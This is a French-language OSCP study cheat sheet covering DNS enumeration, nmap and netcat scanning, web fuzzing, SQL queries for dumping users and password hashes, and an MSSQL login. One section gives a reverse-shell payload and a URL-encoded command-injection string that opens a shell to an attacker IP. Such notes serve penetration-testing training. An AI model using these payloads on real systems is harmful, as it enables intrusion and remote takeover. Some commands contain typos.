Welcome to the cheatseet-oscp wiki!

xfreerdp 
xfreerdp /u: username /p: password /v: ip_address.

Information Gathering

**Enumération DNS** (Entry)
NS : Nom de serveur
R : IPV4
AAAA : IPV6
MX : Serveur de mail
PTR : Recherche inversée 
CNAME : non canonique
TXT : info pour vérification de service etc…

**Command host **
host www.example.com 
Donne le nom de domaine principal associé à l'IPv4/v6.
host -t (-t = option -> NS, MX, TXT etc…)
Exemple : host -t TXT example.com
Exemple : htost -t MX example.com (Affiche les serveur mx + leur priorité). 

**DNS Recon**
dnsrecon (option -d pour préciser le domaine, -t pour le type d’énumération). 
Exemple : dnsrecon -d example.com -t std
Exemple : dnsrecon -d example.com -D ~/list.txt -t brt (brt pour brute, -d pour spécifier un fichier. 

**DNS Enum**
dnsrecon (option -d pour préciser le domaine, -t pour le type d’énumération). 
Exemple : dnsrecon -d example.com -t std
Exemple : dnsrecon -d example.com -D ~/list.txt -t brt (brt pour brute, -d pour spécifier un fichier. 
Exemple : dnsenum example.com (Affiche l'ensemble des entry dns + force le transfert de zone dns + brute force). 

**Fonctionnement TCP**
TCP (Tree hand shake) qui sont : Sync; Ack; Syn-Ack. Session ouverte. 

**Fonctionnement UDP **
Request > Response > Response (Non fiable, pas de controle). 

**TCP avec Netcat** (Outil non conventionnel pour l'analyse de port).
Exemple : nc -nvv -w 1 -z xx.xx.xx.xx ports-ports
(-n pas de résolution dns, v pour la verbosité) -w x pour le timeout -z (n’envoi aucune donnée).
Exemple : nc -nvv -w 1 -z xxx.xxx.xxx.xxx 3388-3390 (précision des ports xxxx to xxxx).

**UDP avec Netcat **
Exemple : UDP protocole sans état, non fiable
Nc -nv -u -z -w1 xx.xx.xx.xx ports-ports  (-u pour UDP)
Exemple : nc -nv -u -z -w 1 192.168.50.149 120-123
Si cible fermé : ICMP Unreachable (attention aux filtrage firewalls, le résultat peut être port ouvert car pas de retour du message ICMP Unreacheable).

**Nmap **(Outil conventionnel) Peut pas etre disponible sur des targets Windows et Linux
Différents types d'analyse
Furtives (Sync, mais ne renvoit pas de ack). A retenir. 
Pour TCP, argument : -sS
Pour UDP, arugement : -sU
Sudo pour l'acces pour l'API.

Combinaison TCP et UDP 
sudo nmap -sU -sS xx.xx.xx.xx  

Sortie Greapable : 
Argument :  -oG nomdefichier.txt

Top Port
nmap -sT -A --top-ports=20 xxx.xxx.xxx.x-253 -oG top-port-sweep.txt
Nmap a une database port : /usr/share/nmap/nmap-services
--osscan-guess forcer nmap a imprimer le résultat trouvé. 
-A active la detection os et des versions 
-vV affiche les versions
-vvv niveau de verbosité

Header Script : 
nmap --script http-headers target

Commande préconisée : 
Top port 300


Commande full port TCP
nmap -sT -Pn -vvv -p- 300 -sV 192.168.215.16
Command full port TCP & UDP
nmap -sT -sU -Pn -vvv -p- -sV target

nmap -Pn -sS -vvv -p- -sV -version-all target
sudo nmap -sV --script "vuln" target 

**Fuzzing**
wfuzz -u http://target/FUZZ /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt --hc 404 (Utiliser seclist > web content)

**Nikto**
nikto -h http://target 

Use > Google Dorks

**Payload reverse shell.**
Attention le payload suivant sh -i >& /dev/tcp/192.168.45.168/443 0>&1 peut ne pas s'executer.
Rajouter devant bash -c "payload"
exemple = ";bash -c "sh+-i+>%26+/dev/tcp/192.168.45.168/443+0>%261" %23

**Gobuster**
Exemple : 
gobuster dir -u http://target -w /usr/share/seclists/Discovery/Web-Content/common.txt 



**SQLi**
select system_user();
select version ();
show databases;
SELECT user, authentication_string FROM mysql.user WHERE user = 'USERNAME'; (username : leon par exemple).

Impacket (Client Kali pour se connecter)
impacket-mssqlclient Administrator:Lab123@iptarget -windows-auth 

SELECT @@version; (gathering info system version).
SELECT name FROM sys.databases; (Affiche toutes les databases). master , tempdb , model et msdb sont des SGBD par défaut.

SELECT * FROM namedatabase.information_schema.tables; (affiche les tables)
select * from namedatabase.dbo.users; (affiche les users)



exiftool -a -u brochure.pdf 
-a pour afficher les balises dupliquées et -u pour afficher les balises inconnues 